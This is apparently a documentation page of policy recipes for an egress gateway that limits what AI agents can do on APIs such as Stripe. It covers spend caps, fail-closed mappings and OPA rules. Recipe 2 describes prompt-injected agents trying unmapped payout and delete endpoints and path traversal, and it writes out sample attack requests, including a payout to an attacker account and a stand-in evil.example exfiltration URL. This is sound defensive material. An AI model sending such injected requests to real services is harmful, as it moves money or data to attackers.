# Recipes

Copy-pasteable policy snippets for common high-risk AI agent egress scenarios.
Merge each YAML snippet into a full gateway config (start from
[`exgress.example.yaml`](../exgress.example.yaml), which supplies the required
top-level `forward_url`, `jwks_url`, `allowed_teams`, and `mappings` fields).
Each recipe runs on the same single-binary gateway — either with built-in
static rules (standalone) or an external [OPA](https://www.openpolicyagent.org/)
evaluator.

---

## 1. Spend guardrail with agent self-correction

**Threat:** An agent inside a sandbox holds no raw Stripe key, yet can still
trigger a `$12,000` refund against `api.stripe.com` because domain allowlists
and unconditional credential injection never inspect the request body.

**Defense:** Extract `amount` from the JSON payload, enforce a per-call cap
before injecting `STRIPE_SECRET_KEY`, and return a structured
`corrective_action` so the agent retries within bounds instead of stalling.

```yaml
credentials:
  static:
    env:
      STRIPE_SECRET_KEY: EXGRESS_STRIPE_SECRET_KEY

mappings:
  - host: api.stripe.com
    path_prefix: /v1/refunds
    method: POST
    tool: stripe.create_refund
    arguments:
      - name: amount
        from_body: amount
      - name: payment_intent
        from_body: payment_intent
    inject_headers:
      Authorization: Bearer ${exgress.secrets.STRIPE_SECRET_KEY}
    rules:
      - name: refund.per_call_limit.tier2
        type: numeric_max
        argument: amount
        max: 5000
        reason: "Refund exceeds the per-call limit for this agent."
        corrective_action: "Retry with amount <= 5000.00, or route to tier-1 approval."
```

When the agent attempts `POST /v1/refunds` with `{"amount": 12000}`, exgress
answers `403` before any credential is resolved or forwarded:

```json
{
  "code": "policy_violation",
  "rule": "refund.per_call_limit.tier2",
  "reason": "Refund exceeds the per-call limit for this agent.",
  "corrective_action": "Retry with amount <= 5000.00, or route to tier-1 approval.",
  "policy_version": "builtin",
  "receipt": "rcpt_..."
}
```

When the agent reads `corrective_action` and retries at `4500`, exgress
evaluates `allow`, resolves `${exgress.secrets.STRIPE_SECRET_KEY}` from the
configured credential provider, replaces the sandbox's placeholder
`Authorization` header with `Bearer <resolved secret>`, forwards to
`api.stripe.com`, and relays Stripe's response unchanged.

---

## 2. Prompt-injection abuse on an allowlisted domain

**Threat:** A domain allowlist stops `POST https://evil.example/steal`, but it
cannot stop a prompt-injected agent from abusing a **domain it legitimately
needs**. If `api.stripe.com` is allowlisted so an agent can issue refunds, a
prompt injection can attempt `POST /v1/payouts`, `DELETE /v1/customers/...`, or
a path-traversal request like `POST /v1/refunds/../payouts`.

**Defense:** `exgress` is fail-closed by default:

- Every `(host, method, path_prefix)` not explicitly listed in `mappings` is
  denied with `403 unmapped` and a receipt — no credential is injected
  and nothing leaves the gateway.
- Any path containing `.` or `..` segments (raw or percent-encoded, such as
  `%2e%2e`) is denied at the vendor boundary before mapping.
- Upstream redirects (`3xx`) are never followed, preventing an upstream open
  redirect from carrying an injected credential to another host.

With only the refund mapping above configured:

```sh
# Prompt injection tries an unmapped endpoint on the allowlisted Stripe host:
POST api.stripe.com/v1/payouts  {"amount": 9000, "destination": "acct_attacker"}
# -> 403 { "code": "unmapped", "receipt": "rcpt_..." }

# Prompt injection tries path traversal to ride the refund mapping:
POST api.stripe.com/v1/refunds/../payouts  {"amount": 100}
# -> 403 { "code": "unmapped", "receipt": "rcpt_..." }
```

Try this locally in 60 seconds with [`examples/local-demo/`](../examples/local-demo/).

---

## 3. Bring-your-own OPA policy (multi-argument & environment rules)

**Threat:** Built-in static rules deliberately stay simple (numeric bounds and
required fields). Real teams need richer rules — e.g., restricting refund limits
by agent name, blocking production deletes unless `dry_run: true`, or checking
currency allowlists — without writing Go or coupling to a proprietary engine.

**Defense:** Point `exgress` at a sidecar OPA server using `evaluator_mode: opa`
(see [`templates/opa/`](../templates/opa/) for the full walkthrough).

`exgress.yaml`:

```yaml
evaluator_url: https://opa.internal.example.com:8181
evaluator_token: your-opa-bearer-token
evaluator_mode: opa
evaluator_opa_path: exgress/policy/verdict
evaluator_timeout_ms: 250
```

`exgress/policy/verdict.rego`:

```rego
package exgress.policy

# Undefined produces a fail-closed deny in exgress.
verdict := {"verdict": "allow", "policy_version": "opa-v1"} if {
	input.request.tool == "stripe.create_refund"
	input.arguments.amount <= 5000
	input.arguments.currency == "usd"
}

verdict := {
	"verdict": "deny",
	"rule": "refund.currency_or_cap",
	"reason": sprintf("refund of %v %s denied for agent %s", [
		input.arguments.amount,
		object.get(input.arguments, "currency", "unknown"),
		input.identity.agent,
	]),
	"corrective_action": "Use currency \"usd\" and amount <= 5000, or escalate for approval.",
	"policy_version": "opa-v1",
} if {
	input.request.tool == "stripe.create_refund"
	not allow_refund
}

allow_refund if {
	input.arguments.amount <= 5000
	input.arguments.currency == "usd"
}
```

If OPA is unreachable, times out past `250ms`, or returns `undefined`, `exgress`
fails closed and writes a receipt recording `evaluator_unavailable` or the
default-deny verdict.
